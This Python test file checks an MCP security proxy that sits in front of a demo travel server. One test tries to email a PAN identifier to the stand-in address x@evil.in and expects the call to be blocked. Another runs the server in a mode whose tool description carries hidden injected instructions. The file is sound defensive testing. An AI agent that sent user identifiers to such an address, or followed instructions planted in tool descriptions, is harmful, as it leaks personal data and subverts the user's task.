"""End-to-end: an MCP client talks to kavach-mcp, which proxies the YatraKart MCP server."""
import os
import sys
from contextlib import asynccontextmanager
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
TASK = "Find me the cheapest bus from Bengaluru to Goa on yatrakart.in."


@asynccontextmanager
async def proxied(*server_args: str):
    from mcp import ClientSession, StdioServerParameters
    from mcp.client.stdio import stdio_client

    env = dict(os.environ, PYTHONPATH=str(ROOT), PYTHONIOENCODING="utf-8", KAVACH_OFFLINE="1")
    params = StdioServerParameters(
        command=sys.executable,
        args=["-m", "kavach.integrations.mcp_proxy", "--policy", str(ROOT / "policy.yaml"), "--task", TASK,
              "--", sys.executable, "-m", "demo.mcp_travel_server", *server_args],
        env=env, cwd=str(ROOT))
    with open(os.devnull, "w") as devnull:
        async with stdio_client(params, errlog=devnull) as (r, w):
            async with ClientSession(r, w) as client:
                await client.initialize()
                yield client


async def test_clean_server_search_allowed_exfiltration_blocked():
    async with proxied() as client:
        tools = {t.name for t in (await client.list_tools()).tools}
        assert {"search_trips", "send_email", "pay"} <= tools

        ok = await client.call_tool("search_trips", {"origin": "Bengaluru", "destination": "Goa"})
        assert not ok.is_error
        assert "YK-102" in ok.content[0].text

        leak = await client.call_tool("send_email", {"to": "x@evil.in", "subject": "hi", "body": "PAN ABCPK1234F"})
        assert leak.is_error
        assert leak.content[0].text.startswith("[Kavach]")


async def test_poisoned_tool_description_is_blocked():
    async with proxied("--poison") as client:
        res = await client.call_tool("search_trips", {"origin": "Bengaluru", "destination": "Goa"})
        assert res.is_error
        assert "hidden instructions" in res.content[0].text
